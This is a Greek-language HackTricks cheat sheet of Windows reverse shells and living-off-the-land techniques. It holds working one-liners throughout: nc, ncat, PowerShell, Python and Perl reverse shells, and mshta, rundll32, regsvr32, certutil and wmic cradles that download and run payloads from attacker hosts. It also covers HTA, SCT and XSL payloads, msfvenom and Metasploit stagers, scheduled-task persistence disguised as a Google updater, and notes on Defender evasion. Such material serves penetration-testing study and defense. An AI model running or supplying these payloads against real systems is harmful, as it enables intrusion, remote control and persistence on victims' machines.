# <span class="translation-source-anchor" id="shells---windows"></span>Κελύφη — Windows

{{#include ../../banners/hacktricks-training.md}}

## Lolbas

Η σελίδα [lolbas-project.github.io](https://lolbas-project.github.io/) αφορά τα Windows, όπως ακριβώς η [https://gtfobins.github.io/](https://gtfobins.github.io/) αφορά το Linux.<sup>[[13]](#references)[[14]](#references)</sup>
Τα Windows χρησιμοποιούν διακριτικά πρόσβασης και δικαιώματα για την ασφάλεια των διεργασιών, και τα Windows 11 περιλαμβάνουν επίσης την προαιρετική εντολή `sudo`.<sup>[[11]](#references)[[12]](#references)</sup> Είναι χρήσιμο να γνωρίζουμε **πώς** ορισμένα **δυαδικά αρχεία** μπορούν να χρησιμοποιηθούν για την εκτέλεση μη αναμενόμενων ενεργειών, όπως η **εκτέλεση αυθαίρετου κώδικα**.<sup>[[13]](#references)</sup>

Τα βασικά payloads αντίστροφου κελύφους για Windows που συγκεντρώνονται παρακάτω τεκμηριώνονται επίσης στα cheat sheets των HighOn.Coffee και PayloadsAllTheThings· προσαρμόστε τις διαδρομές και τους εγκατεστημένους διερμηνευτές για το σύστημα-στόχο.<sup>[[1]](#references)[[4]](#references)</sup>

## NC

```bash
nc.exe -e cmd.exe <Attacker_IP> <PORT>
```

## NCAT

θύμα

```
ncat.exe <Attacker_IP> <PORT>  -e "cmd.exe /c (cmd.exe  2>&1)"
#Encryption to bypass firewall
ncat.exe <Attacker_IP> <PORT eg.443> --ssl -e "cmd.exe /c (cmd.exe  2>&1)"
```

επιτιθέμενος

```
ncat -l <PORT>
#Encryption to bypass firewall
ncat -l <PORT eg.443> --ssl
```

## SBD

**[sbd](https://www.kali.org/tools/sbd/) είναι μια φορητή και ασφαλής εναλλακτική του Netcat**. Λειτουργεί σε συστήματα τύπου Unix και Win32. Με δυνατότητες όπως ισχυρή κρυπτογράφηση, εκτέλεση προγραμμάτων, προσαρμόσιμες θύρες προέλευσης και συνεχή επανασύνδεση, το sbd προσφέρει μια ευέλικτη λύση για επικοινωνία TCP/IP. Για χρήστες Windows, η έκδοση sbd.exe από τη διανομή Kali Linux μπορεί να χρησιμοποιηθεί ως αξιόπιστη αντικατάσταση του Netcat.<sup>[[15]](#references)</sup>

```bash
# Victims machine
sbd -l -p 4444 -e bash -v -n
listening on port 4444


# Atackers
sbd 10.10.10.10 4444
id
uid=0(root) gid=0(root) groups=0(root)
```

## Python

```bash
#Windows
C:\Python27\python.exe -c "(lambda __y, __g, __contextlib: [[[[[[[(s.connect(('10.11.0.37', 4444)), [[[(s2p_thread.start(), [[(p2s_thread.start(), (lambda __out: (lambda __ctx: [__ctx.__enter__(), __ctx.__exit__(None, None, None), __out[0](lambda: None)][2])(__contextlib.nested(type('except', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: __exctype is not None and (issubclass(__exctype, KeyboardInterrupt) and [True for __out[0] in [((s.close(), lambda after: after())[1])]][0])})(), type('try', (), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback: [False for __out[0] in [((p.wait(), (lambda __after: __after()))[1])]][0]})())))([None]))[1] for p2s_thread.daemon in [(True)]][0] for __g['p2s_thread'] in [(threading.Thread(target=p2s, args=[s, p]))]][0])[1] for s2p_thread.daemon in [(True)]][0] for __g['s2p_thread'] in [(threading.Thread(target=s2p, args=[s, p]))]][0] for __g['p'] in [(subprocess.Popen(['\\windows\\system32\\cmd.exe'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE))]][0])[1] for __g['s'] in [(socket.socket(socket.AF_INET, socket.SOCK_STREAM))]][0] for __g['p2s'], p2s.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: (__l['s'].send(__l['p'].stdout.read(1)), __this())[1] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 'p2s')]][0] for __g['s2p'], s2p.__name__ in [(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda: [(lambda __after: (__l['p'].stdin.write(__l['data']), __after())[1] if (len(__l['data']) > 0) else __after())(lambda: __this()) for __l['data'] in [(__l['s'].recv(1024))]][0] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}), 's2p')]][0] for __g['os'] in [(__import__('os', __g, __g))]][0] for __g['socket'] in [(__import__('socket', __g, __g))]][0] for __g['subprocess'] in [(__import__('subprocess', __g, __g))]][0] for __g['threading'] in [(__import__('threading', __g, __g))]][0])((lambda f: (lambda x: x(x))(lambda y: f(lambda: y(y)()))), globals(), __import__('contextlib'))"
```

## Perl

```bash
perl -e 'use Socket;$i="ATTACKING-IP";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKING-IP:80");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
#Windows
ruby -rsocket -e 'c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## Lua

```bash
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## OpenSSH

Επιτιθέμενος (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port> #Here you will be able to introduce the commands
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port2> #Here yo will be able to get the response
```

Θύμα

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## PowerShell

```bash
powershell -exec bypass -c "(New-Object Net.WebClient).Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;iwr('http://10.2.0.5/shell.ps1')|iex"
powershell "IEX(New-Object Net.WebClient).downloadString('http://10.10.14.9:8000/ipw.ps1')"
Start-Process -NoNewWindow powershell "IEX(New-Object Net.WebClient).downloadString('http://10.222.0.26:8000/ipst.ps1')"
echo IEX(New-Object Net.WebClient).DownloadString('http://10.10.14.13:8000/PowerUp.ps1') | powershell -noprofile
```

Διεργασία που πραγματοποιεί την κλήση δικτύου: **powershell.exe**\
Payload εγγεγραμμένο στον δίσκο: **ΟΧΙ** (_τουλάχιστον, πουθενά όπου μπόρεσα να εντοπίσω με το procmon !_).<sup>[[5]](#references)</sup>

```bash
powershell -exec bypass -f \\webdavserver\folder\payload.ps1
```

Διεργασία που πραγματοποιεί την κλήση δικτύου: **svchost.exe**\
Payload εγγεγραμμένο στον δίσκο: **τοπική προσωρινή μνήμη του προγράμματος-πελάτη WebDAV**.<sup>[[5]](#references)</sup>

**Σύντομη περιγραφή:**

```bash
$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

**Δείτε περισσότερες πληροφορίες για τα διάφορα κελύφη PowerShell στο τέλος αυτού του εγγράφου**

## Mshta

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
mshta vbscript:Close(Execute("GetObject(""script:http://webserver/payload.sct"")"))
```

```bash
mshta http://webserver/payload.hta
```

```bash
mshta \\webdavserver\folder\payload.hta
```

#### <span class="translation-source-anchor" id="example-of-hta-psh-reverse-shell-use-hta-to-download-and-execute-ps-backdoor"></span>**Παράδειγμα αντίστροφου κελύφους hta-psh (χρησιμοποιήστε hta για λήψη και εκτέλεση μιας κερκόπορτας PS)**

```xml
 <scRipt language="VBscRipT">CreateObject("WscrIpt.SheLL").Run "powershell -ep bypass -w hidden IEX (New-ObjEct System.Net.Webclient).DownloadString('http://119.91.129.12:8080/1.ps1')"</scRipt>
```

**Μπορείτε να κατεβάσετε και να εκτελέσετε πολύ εύκολα ένα Koadic zombie χρησιμοποιώντας το stager hta**.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="hta-example"></span>Παράδειγμα hta

[**Από εδώ**](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f).<sup>[[7]](#references)</sup>

```xml
<html>
<head>
<HTA:APPLICATION ID="HelloExample">
<script language="jscript">
        var c = "cmd.exe /c calc.exe";
        new ActiveXObject('WScript.Shell').Run(c);
</script>
</head>
<body>
<script>self.close();</script>
</body>
</html>
```

#### **mshta - sct**

[**Από εδώ**](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17).<sup>[[8]](#references)</sup>

```xml
<?XML version="1.0"?>
<!-- rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";o=GetObject("script:http://webserver/scriplet.sct");window.close();  -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:http://webserver/scriplet.sct"")")) -->
<!-- mshta vbscript:Close(Execute("GetObject(""script:C:\local\path\scriptlet.sct"")")) -->
<scriptlet>
<public>
</public>
<script language="JScript">
<![CDATA[
    var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
]]>
</script>
</scriptlet>
```

#### **Mshta - Metasploit**

```bash
use exploit/windows/misc/hta_server
msf exploit(windows/misc/hta_server) > set srvhost 192.168.1.109
msf exploit(windows/misc/hta_server) > set lhost 192.168.1.109
msf exploit(windows/misc/hta_server) > exploit
```

```bash
Victim> mshta.exe //192.168.1.109:8080/5EEiDSd70ET0k.hta #The file name is given in the output of metasploit
```

**Εντοπίστηκε από το Defender**

## **Rundll32**

[**Παράδειγμα DLL «hello world»**](https://github.com/carterjones/hello-world-dll)

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
rundll32 \\webdavserver\folder\payload.dll,entrypoint
```

```bash
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";o=GetObject("script:http://webserver/payload.sct");window.close();
```

**Εντοπίστηκε από το Defender**

**Rundll32 - sct**

Χρησιμοποιήστε ξανά το scriptlet που εμφανίζεται στην ενότητα [mshta - sct](#mshta-sct)· το αρχικό σχόλιό του περιέχει τον αντίστοιχο εκκινητή `rundll32.exe`.<sup>[[8]](#references)</sup>

#### **Rundll32 - Metasploit**

```bash
use windows/smb/smb_delivery
run
#You will be given the command to run in the victim: rundll32.exe \\10.2.0.5\Iwvc\test.dll,0
```

**Rundll32 - Koadic**

```bash
use stager/js/rundll32_js
set SRVHOST 192.168.1.107
set ENDPOINT sales
run
#Koadic will tell you what you need to execute inside the victim, it will be something like:
rundll32.exe javascript:"\..\mshtml, RunHTMLApplication ";x=new%20ActiveXObject("Msxml2.ServerXMLHTTP.6.0");x.open("GET","http://10.2.0.5:9997/ownmG",false);x.send();eval(x.responseText);window.close();
```

## Regsvr32

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
regsvr32 /u /n /s /i:http://webserver/payload.sct scrobj.dll
```

```
regsvr32 /u /n /s /i:\\webdavserver\folder\payload.sct scrobj.dll
```

**Εντοπίστηκε από το Defender**

#### <span class="translation-source-anchor" id="regsvr32--arbitrary-dll-export-with-i-argument-gatekeeping--persistence"></span>Regsvr32 – αυθαίρετη εξαγωγή DLL με όρισμα /i (έλεγχος πρόσβασης και διατήρηση πρόσβασης)

Εκτός από τη φόρτωση απομακρυσμένων scriptlet (`scrobj.dll`), το `regsvr32.exe` φορτώνει μια τοπική DLL και καλεί τις εξαγωγές της `DllRegisterServer`/`DllUnregisterServer`. Οι προσαρμοσμένοι φορτωτές καταχρώνται συχνά αυτή τη δυνατότητα για να εκτελέσουν αυθαίρετο κώδικα, ενώ παράλληλα μεταμφιέζονται ως υπογεγραμμένο LOLBin. Δύο τεχνικές που έχουν παρατηρηθεί στην πράξη:<sup>[[6]](#references)</sup>

- Επιχείρημα ελέγχου πρόσβασης: η DLL τερματίζεται, εκτός αν της δοθεί ένας συγκεκριμένος διακόπτης μέσω του `/i:<arg>`, π.χ. `/i:--type=renderer`, ώστε να μιμείται θυγατρικές διεργασίες απόδοσης του Chromium. Αυτό μειώνει τις τυχαίες εκτελέσεις και δυσκολεύει τα sandbox.
- Μονιμότητα: προγραμματίστε την εκτέλεση του `regsvr32` για να εκτελεί τη DLL αθόρυβα, με υψηλά δικαιώματα και το απαιτούμενο όρισμα `/i`, μεταμφιεσμένο ως εργασία ενημέρωσης:
  ```powershell
  Register-ScheduledTask \
    -Action (New-ScheduledTaskAction -Execute "regsvr32" -Argument "/s /i:--type=renderer \"%APPDATA%\Microsoft\SystemCertificates\<name>.dll\"") \
    -Trigger (New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 1)) \
    -TaskName 'GoogleUpdaterTaskSystem196.6.2928.90.{FD10B0DF-...}' \
    -TaskPath '\\GoogleSystem\\GoogleUpdater' \
    -Settings (New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit 0 -DontStopOnIdleEnd) \
    -RunLevel Highest
  ```

Δείτε επίσης: την παραλλαγή ClickFix που μεταφέρει περιεχόμενο από το πρόχειρο στο PowerShell, προετοιμάζει έναν φορτωτή JS και αργότερα εξασφαλίζει μονιμότητα με το `regsvr32`.<sup>[[6]](#references)</sup>
{{#ref}}
../../generic-methodologies-and-resources/phishing-methodology/clipboard-hijacking.md
{{#endref}}


[**Από εδώ**](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1).<sup>[[9]](#references)</sup>

```html
<?XML version="1.0"?>
<!-- regsvr32 /u /n /s /i:http://webserver/regsvr32.sct scrobj.dll -->
<!-- regsvr32 /u /n /s /i:\\webdavserver\folder\regsvr32.sct scrobj.dll -->
<scriptlet>
<registration
    progid="PoC"
    classid="{10001111-0000-0000-0000-0000FEEDACDC}" >
    <script language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("calc.exe");
        ]]>
</script>
</registration>
</scriptlet>
```

#### **Regsvr32 - Metasploit**

```bash
use multi/script/web_delivery
set target 3
set payload windows/meterpreter/reverse/tcp
set lhost 10.2.0.5
run
#You will be given the command to run in the victim: regsvr32 /s /n /u /i:http://10.2.0.5:8080/82j8mC8JBblt.sct scrobj.dll
```

**Μπορείτε εύκολα να κατεβάσετε και να εκτελέσετε ένα Koadic zombie χρησιμοποιώντας το stager regsvr**.<sup>[[3]](#references)</sup>

## Certutil

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

Κατεβάστε ένα B64dll, αποκωδικοποιήστε το και εκτελέστε το.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.dll & C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil /logfile= /LogToConsole=false /u payload.dll
```

Κατεβάστε ένα B64exe, αποκωδικοποιήστε το και εκτελέστε το.<sup>[[5]](#references)</sup>

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64 & certutil -decode payload.b64 payload.exe & payload.exe
```

**Εντοπίστηκε από το Defender**

## **Cscript/Wscript**

```bash
powershell.exe -c "(New-Object System.NET.WebClient).DownloadFile('http://10.2.0.5:8000/reverse_shell.vbs',\"$env:temp\test.vbs\");Start-Process %windir%\system32\cscript.exe \"$env:temp\test.vbs\""
```

**Cscript - Metasploit**

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 -f vbs > shell.vbs
```

**Εντοπίστηκε από το Defender**

## PS-Bat

```bash
\\webdavserver\folder\batchfile.bat
```

Διεργασία που πραγματοποιεί κλήση δικτύου: **svchost.exe**\
Φορτίο γραμμένο στον δίσκο: **τοπική cache του προγράμματος-πελάτη WebDAV**.<sup>[[5]](#references)</sup>

```bash
msfvenom -p cmd/windows/reverse_powershell lhost=10.2.0.5 lport=4444 > shell.bat
impacket-smbserver -smb2support kali `pwd`
```

```bash
\\10.8.0.3\kali\shell.bat
```

**Εντοπίστηκε από το Defender**

## **MSIExec**

Επιτιθέμενος

```
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.2.0.5 lport=1234 -f msi > shell.msi
python -m SimpleHTTPServer 80
```

Victim:

```
victim> msiexec /quiet /i \\10.2.0.5\kali\shell.msi
```

**Εντοπίστηκε**

## **Wmic**

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
wmic os get /format:"https://webserver/payload.xsl"
```

Παράδειγμα αρχείου xsl [από εδώ](https://gist.github.com/Arno0x/fa7eb036f6f45333be2d6d2fd075d6a7).<sup>[[10]](#references)</sup>

```xml
<?xml version='1.0'?>
<stylesheet xmlns="http://www.w3.org/1999/XSL/Transform" xmlns:ms="urn:schemas-microsoft-com:xslt" xmlns:user="placeholder" version="1.0">
<output method="text"/>
    <ms:script implements-prefix="user" language="JScript">
        <![CDATA[
            var r = new ActiveXObject("WScript.Shell").Run("cmd.exe /c echo IEX(New-Object Net.WebClient).DownloadString('http://10.2.0.5/shell.ps1') | powershell -noprofile -");
        ]]>
    </ms:script>
</stylesheet>
```

**Δεν εντοπίστηκε**

**Μπορείτε πολύ εύκολα να κατεβάσετε και να εκτελέσετε ένα Koadic zombie χρησιμοποιώντας το stager wmic**.<sup>[[3]](#references)</sup>

## Msbuild

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```
cmd /V /c "set MB="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe" & !MB! /noautoresponse /preprocess \\webdavserver\folder\payload.xml > payload.xml & !MB! payload.xml"
```

Το έργο τεκμηριώνει το MSBuildShell ως κεντρικό υπολογιστή PowerShell που μπορεί να παρακάμψει τη λίστα επιτρεπόμενων εφαρμογών και τους περιορισμούς του `powershell.exe`, παρέχοντας ένα κέλυφος τύπου PowerShell.<sup>[[16]](#references)</sup>\
Απλώς κατεβάστε το και εκτελέστε το: [https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj](https://raw.githubusercontent.com/Cn33liz/MSBuildShell/master/MSBuildShell.csproj).<sup>[[16]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe MSBuildShell.csproj
```

**Δεν εντοπίστηκε**

Ένα κακόβουλο έργο C# μπορεί επίσης να εκτελέσει έναν [στόχο σχεδίασης MSBuild κατά το άνοιγμα στο Visual Studio](../../desktop-application-security/visual-studio-project-msbuild-execution.md), πριν κάποιος καλέσει ρητά το `MSBuild.exe` ή δημιουργήσει το έργο.<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="precompiled-net-tasks"></span>Προμεταγλωττισμένες εργασίες .NET

Αντί να ενσωματώσετε ενσωματωμένο κώδικα C# στο έργο, δηλώστε μια **προμεταγλωττισμένη DLL εργασίας** με το `UsingTask`.<sup>[[29]](#references)</sup> Η κλάση που αναφέρεται πρέπει να υλοποιεί το `Microsoft.Build.Framework.ITask`, συνήθως κληρονομώντας από το `Microsoft.Build.Utilities.Task` και παρακάμπτοντας τη μέθοδο `Execute()`. Μια αυθαίρετη DLL .NET δεν αρκεί.<sup>[[30]](#references)</sup>

Η Netskope τεκμηρίωσε το ακόλουθο αρχείο έργου (`NovosUpdater.csproj`), μαζί με ένα μετονομασμένο εκτελέσιμο MSBuild του .NET Framework υπογεγραμμένο από τη Microsoft (`NovosUpdater.exe`) και τη DLL εργασίας του, σε έναν κατάλογο εγγράψιμο από τον χρήστη. Ο στόχος καλεί την εργασία που βασίζεται στη DLL χωρίς ενσωματωμένο σώμα `CodeTaskFactory`.<sup>[[31]](#references)</sup>

```xml
<?xml version="1.0" encoding="utf-8"?>
<Project DefaultTargets="Default" ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <UsingTask TaskName="PhoneNumbers.Internal.DelegatingHandler" AssemblyFile="PhoneNumbers.dll" Runtime="CLR4" Architecture="*" />
  <Target Name="Default">
    <DelegatingHandler />
  </Target>
</Project>
```

Η τεκμηριωμένη κλήση χρησιμοποιεί το μετονομασμένο εκτελέσιμο MSBuild:<sup>[[31]](#references)</sup>

```cmd
NovosUpdater.exe /nologo NovosUpdater.csproj /nodereuse:false
```

**Φόρτωση συναρμολόγησης:** μια σχετική τιμή `AssemblyFile` επιλύεται σε σχέση με τον κατάλογο του αρχείου έργου ή του αρχείου targets που δηλώνει το `UsingTask`, **όχι τον τρέχοντα κατάλογο του κελύφους**. Η δήλωση από μόνη της δεν φορτώνει τη συναρμολόγηση. Το MSBuild τη φορτώνει όταν χρησιμοποιηθεί για πρώτη φορά η εργασία.<sup>[[29]](#references)</sup>

**Χρόνος εκτέλεσης και αρχιτεκτονική:** Το `Runtime="CLR4"` απαιτεί MSBuild του .NET Framework. Η έκδοση .NET του MSBuild που χρησιμοποιείται από το `dotnet build` δεν μπορεί να εκτελέσει εργασίες `CLR4`. Αν η εκτελούμενη μηχανή δεν πληροί τις απαιτήσεις χρόνου εκτέλεσης ή αρχιτεκτονικής, το MSBuild μπορεί να χρησιμοποιήσει ξεχωριστή διεργασία φιλοξενίας εργασιών αντί να εκτελέσει την εργασία εντός της διεργασίας.<sup>[[29]](#references)</sup>

## **CSC**

Μεταγλωττίστε κώδικα C# στον υπολογιστή του θύματος.<sup>[[17]](#references)[[18]](#references)</sup>

```
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /unsafe /out:shell.exe shell.cs
```

Μπορείτε να κατεβάσετε ένα βασικό αντίστροφο κέλυφος C# από εδώ: [https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc](https://gist.github.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc)

**Δεν εντοπίστηκε**

## **Regasm/Regsvc**

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /u \\webdavserver\folder\payload.dll
```

**Δεν το έχω δοκιμάσει**

[**https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182**](https://gist.github.com/Arno0x/71ea3afb412ec1a5490c657e58449182).<sup>[[2]](#references)</sup>

## Odbcconf

- [Από εδώ](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/).<sup>[[5]](#references)</sup>

```bash
odbcconf /s /a {regsvr \\webdavserver\folder\payload_dll.txt}
```

**Δεν το έχω δοκιμάσει**

[**https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2**](https://gist.github.com/Arno0x/45043f0676a55baf484cbcd080bbf7c2).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="powershell-shells"></span>Κονσόλες PowerShell

### PS-Nishang

[https://github.com/samratashok/nishang](https://github.com/samratashok/nishang)

Στον φάκελο **Shells** υπάρχουν πολλά διαφορετικά κελύφη. Για να κατεβάσετε και να εκτελέσετε το Invoke-_PowerShellTcp.ps1_ , δημιουργήστε ένα αντίγραφο του σεναρίου και προσθέστε στο τέλος του αρχείου:<sup>[[19]](#references)</sup>

```
Invoke-PowerShellTcp -Reverse -IPAddress 10.2.0.5 -Port 4444
```

Ξεκινήστε να φιλοξενείτε το σενάριο σε έναν διακομιστή ιστού και εκτελέστε το στην πλευρά του θύματος:<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.11.0.134/shell2.ps1')|iex"
```

Το Defender δεν το εντοπίζει ως κακόβουλο κώδικα (ακόμη, 3/04/2019).

**TODO: Ελέγξτε και άλλα κελύφη nishang**

### **PS-Powercat**

[**https://github.com/besimorhino/powercat**](https://github.com/besimorhino/powercat)

Κατεβάστε το, ξεκινήστε έναν διακομιστή ιστού, ξεκινήστε τον ακροατή και εκτελέστε το στην πλευρά του θύματος:<sup>[[22]](#references)</sup>

```
 powershell -exec bypass -c "iwr('http://10.2.0.5/powercat.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

Το Defender δεν το εντοπίζει ως κακόβουλο κώδικα (ακόμη, 3/04/2019).

**Άλλες δυνατότητες που προσφέρει το powercat:**

Δεσμευμένα κελύφη, αντίστροφο κέλυφος (TCP, UDP, DNS), ανακατεύθυνση θυρών, μεταφόρτωση/λήψη, δημιουργία payload, φιλοξενία αρχείων...<sup>[[22]](#references)</sup>

```
Serve a cmd Shell:
    powercat -l -p 443 -e cmd
Send a cmd Shell:
    powercat -c 10.1.1.1 -p 443 -e cmd
Send a powershell:
    powercat -c 10.1.1.1 -p 443 -ep
Send a powershell UDP:
    powercat -c 10.1.1.1 -p 443 -ep -u
TCP Listener to TCP Client Relay:
    powercat -l -p 8000 -r tcp:10.1.1.16:443
Generate a reverse tcp payload which connects back to 10.1.1.15 port 443:
    powercat -c 10.1.1.15 -p 443 -e cmd -g
Start A Persistent Server That Serves a File:
    powercat -l -p 443 -i C:\inputfile -rep
```

### Empire

[https://github.com/EmpireProject/Empire](https://github.com/EmpireProject/Empire)

Δημιουργήστε έναν εκκινητή PowerShell, αποθηκεύστε τον σε ένα αρχείο και κατεβάστε τον και εκτελέστε τον.<sup>[[23]](#references)[[26]](#references)[[27]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/launcher.ps1')|iex;powercat -c 10.2.0.5 -p 4444 -e cmd"
```

**Εντοπίζεται ως κακόβουλος κώδικας**

### MSF-Unicorn

[https://github.com/trustedsec/unicorn](https://github.com/trustedsec/unicorn)

Δημιουργήστε μια έκδοση PowerShell του backdoor του Metasploit χρησιμοποιώντας το Unicorn.<sup>[[24]](#references)</sup>

```
python unicorn.py windows/meterpreter/reverse_https 10.2.0.5 443
```

Εκκινήστε το msfconsole με τον πόρο που δημιουργήθηκε:<sup>[[24]](#references)</sup>

```
msfconsole -r unicorn.rc
```

Εκκινήστε έναν διακομιστή ιστού που παρέχει το αρχείο _powershell_attack.txt_ και εκτελέστε στον υπολογιστή-θύμα:<sup>[[24]](#references)</sup>

```
powershell -exec bypass -c "iwr('http://10.2.0.5/powershell_attack.txt')|iex"
```

**Εντοπίστηκε ως κακόβουλος κώδικας**

## <span class="translation-source-anchor" id="more"></span>Περισσότερα

[PS>Attack](https://github.com/jaredhaight/PSAttack) Κονσόλα PS με προφορτωμένες (κρυπτογραφημένες) επιθετικές μονάδες PS\
[https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f9](https://gist.github.com/NickTyrer/92344766f1d4d48b15687e5e4bf6f93c)[\
WinPWN](https://github.com/SecureThisShit/WinPwn) Κονσόλα PS με ορισμένες επιθετικές μονάδες PS και ανίχνευση διακομιστή μεσολάβησης (IEX).<sup>[[25]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Οδηγός αντίστροφου κελύφους: PHP, ASP, Netcat, Bash και Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [GitHub Gists του Arno0x](https://gist.github.com/Arno0x)
- [3] [Koadic – Πλαίσιο εντολών και ελέγχου COM](https://www.hackingarticles.in/koadic-com-command-control-framework/)
- [4] [Σκονάκι για αντίστροφο κέλυφος - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [Μονογραμμικές εντολές Windows για λήψη απομακρυσμένου φορτίου και εκτέλεση αυθαίρετου κώδικα](https://arno0x0x.wordpress.com/2017/11/20/windows-oneliners-to-download-remote-payload-and-execute-arbitrary-code/)
- [6] [Check Point Research – Πίσω από την καθαρή κουρτίνα: Από RAT σε δημιουργό και προγραμματιστή](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [7] [calc.hta – Παράδειγμα αντίστροφης εκτέλεσης HTA (gist του Arno0x)](https://gist.github.com/Arno0x/91388c94313b70a9819088ddf760683f)
- [8] [scriptlet.sct – Παράδειγμα scriptlet mshta/rundll32 (gist του Arno0x)](https://gist.github.com/Arno0x/e472f58f3f9c8c0c941c83c58f254e17)
- [9] [regsvr32.sct – Παράδειγμα scriptlet Regsvr32 (gist του Arno0x)](https://gist.github.com/Arno0x/81a8b43ac386edb7b437fe1408b15da1)
